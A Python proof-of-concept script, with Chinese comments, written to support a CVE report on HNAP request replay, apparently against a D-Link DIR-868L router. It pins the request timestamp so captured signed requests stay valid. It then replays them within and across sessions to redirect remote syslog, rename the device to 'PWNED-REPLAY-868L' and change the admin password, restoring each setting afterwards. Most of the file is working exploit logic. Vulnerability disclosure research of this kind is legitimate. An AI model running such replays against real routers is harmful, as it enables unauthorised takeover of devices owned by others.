#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""hnap_set_replay_test.py — E1: Set* 动作逐字节重放,影响实证 (CVE 申报补强)
=====================================================================
E1a SetSysLogSettings  重放改远程日志配置(跨会话)
E1b SetDeviceSettings  重放改 DeviceName(跨会话)
E1c SetDeviceSettings  重放改管理员密码(同会话;立即恢复原密码)

设计要点:
  - 捕获请求统一钉 ts=1000000000(1e9):T5 实测 now-form 8位值跨会话数分钟后
    被拒、恒定远值一直有效 —— 用 1e9 才能让"跨会话重放"判定干净。
  - E1c 用明文 AdminPassword(<128 字符):encrypt.php AES_Decrypt128 对
    strlen<128 的输入原样返回(equip 等价于真实前端 AES 密文路径的同一 sink)。
  - 每次重放前把配置改回安全值,使"重放后配置再次变为攻击者值"逐次可验证。
  - 不改动既有归档脚本;参数经 ACTION_PARAMS 运行时注入。
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from hnap_replay_test import (ACTION_PARAMS, PWD, login, send_action, show,
                              ts_default)  # noqa

PIN_TS = "1000000000"
SLEEP = 2
PWN_NAME = "PWNED-REPLAY-868L"
NEW_PWD = "ReplayPwn123"
rows = []


def record(name, expect, actual, ok):
    rows.append((name, expect, actual, ok))


def fresh_login(pwd=None):
    if pwd is None:
        pwd = PWD
    cred = login(user="Admin", pwd=pwd)
    if cred is None and pwd != "":
        cred = login(user="Admin", pwd="")
    return cred


def get_cfg(action, priv, uid, tag):
    code, res, text, _ = send_action(action, priv, uid, None, tag)
    show(tag, "", code, res)
    return text


def xmlval(text, tag):
    o, c = "<%s>" % tag, "</%s>" % tag
    if o in text and c in text:
        return text[text.find(o) + len(o):text.find(c)]
    return "(无)"


def set_action(action, params, priv, uid, ts, tag):
    ACTION_PARAMS[action] = params
    code, res, text, ts_use = send_action(action, priv, uid, ts, tag)
    show(tag, ts_use if ts else "新鲜", code, res)
    return code, res, text


def e1a(priv, uid):
    print("\n" + "=" * 72)
    print("[E1a] SetSysLogSettings 重放(远程日志配置, 跨会话)")
    print("=" * 72)
    # 基线
    text = get_cfg("GetSysLogSettings", priv, uid, "e1a_base")
    base_syslog, base_ip = xmlval(text, "SysLog"), xmlval(text, "IPAddress")
    print("    当前配置: SysLog=%s IPAddress=%s" % (base_syslog, base_ip))
    time.sleep(SLEEP)
    # 捕获请求(钉 ts=1e9)
    cap = {"SysLog": "true", "IPAddress": "10.10.10.10"}
    code, res, _ = set_action("SetSysLogSettings", cap, priv, uid, PIN_TS,
                              "e1a_capture")
    record("E1a 捕获请求(ts=1e9)", "OK", res, res.upper() == "OK")
    time.sleep(SLEEP)
    text = get_cfg("GetSysLogSettings", priv, uid, "e1a_v0")
    record("E1a 配置变为攻击者值", "true/10.10.10.10",
           "%s/%s" % (xmlval(text, "SysLog"), xmlval(text, "IPAddress")),
           xmlval(text, "SysLog") == "true")
    time.sleep(SLEEP)
    # 逐字节重放 x3, 每次先改回再重放再验证
    for i in range(3):
        set_action("SetSysLogSettings", {"SysLog": "false", "IPAddress": ""},
                   priv, uid, None, "e1a_rv%d" % i)
        time.sleep(SLEEP)
        text = get_cfg("GetSysLogSettings", priv, uid, "e1a_rv%d_v" % i)
        assert_rv = xmlval(text, "SysLog") == "false"
        time.sleep(SLEEP)
        code, res, _ = set_action("SetSysLogSettings", cap, priv, uid, PIN_TS,
                                  "e1a_replay%d" % i)
        time.sleep(SLEEP)
        text = get_cfg("GetSysLogSettings", priv, uid, "e1a_replay%d_v" % i)
        got = xmlval(text, "SysLog")
        record("E1a 重放#%d 再改配置" % (i + 1),
               "OK + true/10.10.10.10",
               "%s + %s" % (res, got),
               res.upper() == "OK" and got == "true" and assert_rv)
        time.sleep(SLEEP)
    # 跨会话重放
    print("[E1a] 新登录 S2(新 uid/PrivateKey) 重放同一请求")
    cred2 = fresh_login()
    if cred2 is None:
        record("E1a 跨会话重放", "OK", "第二次登录失败", None)
        return
    priv2, uid2 = cred2
    time.sleep(SLEEP)
    code, res, _ = set_action("SetSysLogSettings", cap, priv2, uid2, PIN_TS,
                              "e1a_xsess")
    time.sleep(SLEEP)
    text = get_cfg("GetSysLogSettings", priv2, uid2, "e1a_xsess_v")
    got = xmlval(text, "SysLog")
    record("E1a 跨会话重放(新uid/key, 同ts同HMAC)", "OK + true",
           "%s + %s" % (res, got), res.upper() == "OK" and got == "true")
    # 收尾还原
    set_action("SetSysLogSettings", {"SysLog": "false", "IPAddress": ""},
               priv2, uid2, None, "e1a_cleanup")
    time.sleep(SLEEP)
    text = get_cfg("GetSysLogSettings", priv2, uid2, "e1a_cleanup_v")
    print("    还原后: SysLog=%s IPAddress=%s"
          % (xmlval(text, "SysLog"), xmlval(text, "IPAddress")))


def e1b(priv, uid):
    print("\n" + "=" * 72)
    print("[E1b] SetDeviceSettings 重放(DeviceName, 跨会话)")
    print("=" * 72)
    text = get_cfg("GetDeviceSettings", priv, uid, "e1b_base")
    base_name = xmlval(text, "DeviceName")
    print("    当前 DeviceName=%s" % base_name)
    time.sleep(SLEEP)
    # CAPTCHA 不发 -> 模板走 else 分支保留当前值; PresentationURL 发标准值保 hostname
    cap = {"DeviceName": PWN_NAME,
           "PresentationURL": "http://dlinkrouter.local/"}
    code, res, _ = set_action("SetDeviceSettings", cap, priv, uid, PIN_TS,
                              "e1b_capture")
    record("E1b 捕获请求(ts=1e9)", "OK", res, res.upper() == "OK")
    time.sleep(SLEEP)
    text = get_cfg("GetDeviceSettings", priv, uid, "e1b_v0")
    record("E1b DeviceName 变为攻击者值", PWN_NAME, xmlval(text, "DeviceName"),
           xmlval(text, "DeviceName") == PWN_NAME)
    time.sleep(SLEEP)
    for i in range(2):
        set_action("SetDeviceSettings",
                   {"DeviceName": base_name,
                    "PresentationURL": "http://dlinkrouter.local/"},
                   priv, uid, None, "e1b_rv%d" % i)
        time.sleep(SLEEP)
        code, res, _ = set_action("SetDeviceSettings", cap, priv, uid, PIN_TS,
                                  "e1b_replay%d" % i)
        time.sleep(SLEEP)
        text = get_cfg("GetDeviceSettings", priv, uid, "e1b_replay%d_v" % i)
        got = xmlval(text, "DeviceName")
        record("E1b 重放#%d 再改 DeviceName" % (i + 1), "OK + " + PWN_NAME,
               "%s + %s" % (res, got), res.upper() == "OK" and got == PWN_NAME)
        time.sleep(SLEEP)
    print("[E1b] 新登录 S2 重放同一请求")
    cred2 = fresh_login()
    if cred2 is None:
        record("E1b 跨会话重放", "OK", "第二次登录失败", None)
    else:
        priv2, uid2 = cred2
        time.sleep(SLEEP)
        code, res, _ = set_action("SetDeviceSettings", cap, priv2, uid2,
                                  PIN_TS, "e1b_xsess")
        time.sleep(SLEEP)
        text = get_cfg("GetDeviceSettings", priv2, uid2, "e1b_xsess_v")
        got = xmlval(text, "DeviceName")
        record("E1b 跨会话重放", "OK + " + PWN_NAME, "%s + %s" % (res, got),
               res.upper() == "OK" and got == PWN_NAME)
        set_action("SetDeviceSettings",
                   {"DeviceName": base_name,
                    "PresentationURL": "http://dlinkrouter.local/"},
                   priv2, uid2, None, "e1b_cleanup")


def e1c(priv, uid):
    print("\n" + "=" * 72)
    print("[E1c] SetDeviceSettings ChangePassword 重放(同会话, 立即恢复)")
    print("=" * 72)
    text = get_cfg("GetDeviceSettings", priv, uid, "e1c_base")
    base_name = xmlval(text, "DeviceName")
    time.sleep(SLEEP)
    # 明文密码(11 字符 <128 -> encrypt.php 原样采用)
    cap = {"DeviceName": base_name,
           "PresentationURL": "http://dlinkrouter.local/",
           "ChangePassword": "true", "AdminPassword": NEW_PWD}
    code, res, _ = set_action("SetDeviceSettings", cap, priv, uid, PIN_TS,
                              "e1c_capture")
    record("E1c 改密请求(ts=1e9)", "OK", res, res.upper() == "OK")
    time.sleep(SLEEP)
    # 验证密码真的变了: 原密码应失败, 新密码应成功(注意控制失败登录次数)
    cred_old = login(user="Admin", pwd=PWD)
    record("E1c 旧密码失效", "失败", "成功" if cred_old else "失败",
           cred_old is None)
    cred_new = fresh_login(NEW_PWD)
    record("E1c 新密码生效", "成功", "成功" if cred_new else "失败",
           cred_new is not None)
    if cred_new is None:
        print("[!] 新密码登录失败且原密码也失败 —— 立即用 S1 改回原密码")
        cap2 = dict(cap, AdminPassword=PWD)
        set_action("SetDeviceSettings", cap2, priv, uid, None, "e1c_rescue")
        return
    time.sleep(SLEEP)
    # 同会话(S1)逐字节重放改密请求
    code, res, _ = set_action("SetDeviceSettings", cap, priv, uid, PIN_TS,
                              "e1c_replay")
    time.sleep(3)
    cred_chk = login(user="Admin", pwd=NEW_PWD)
    record("E1c 同会话重放改密", "OK + 新密码仍生效",
           "%s + %s" % (res, "成功" if cred_chk else "失败"),
           res.upper() == "OK" and cred_chk is not None)
    # 登出前立即恢复: 用存活会话把密码改回原密码
    restorer = cred_chk or cred_new   # 优先 S1(若重放后仍活), 否则新密码会话
    rpriv, ruid = restorer
    print("[E1c] 立即恢复: 改回原密码 (用 uid=%s...)" % ruid[:8])
    cap2 = dict(cap, AdminPassword=PWD)
    code, res, _ = set_action("SetDeviceSettings", cap2, rpriv, ruid, None,
                              "e1c_restore")
    record("E1c 恢复请求", "OK", res, res.upper() == "OK")
    time.sleep(SLEEP)
    cred_r = fresh_login(PWD)
    record("E1c 恢复验证(原密码可登录)", "成功",
           "成功" if cred_r else "失败", cred_r is not None)
    cred_n = login(user="Admin", pwd=NEW_PWD)
    record("E1c 新密码已清除", "失败", "成功" if cred_n else "失败",
           cred_n is None)


def main():
    print("=" * 72)
    print("E1 Set* 重放实验  %s" % time.strftime("%F %T"))
    print("=" * 72)
    cred = fresh_login()
    if cred is None:
        sys.exit("[-] 登录失败,中止")
    priv, uid = cred
    print("    priv=%s uid=%s" % (priv, uid))
    e1a(priv, uid)
    time.sleep(SLEEP)
    e1b(priv, uid)
    time.sleep(SLEEP)
    e1c(priv, uid)
    print("\n" + "=" * 72)
    print("E1 判定汇总:")
    for name, expect, actual, ok in rows:
        flag = {True: "符合预期", False: "!! 偏差 !!", None: "未完成"}[ok]
        print("  %-36s 期望[%s] 实际[%s] -> %s" % (name, expect, actual, flag))


if __name__ == "__main__":
    main()
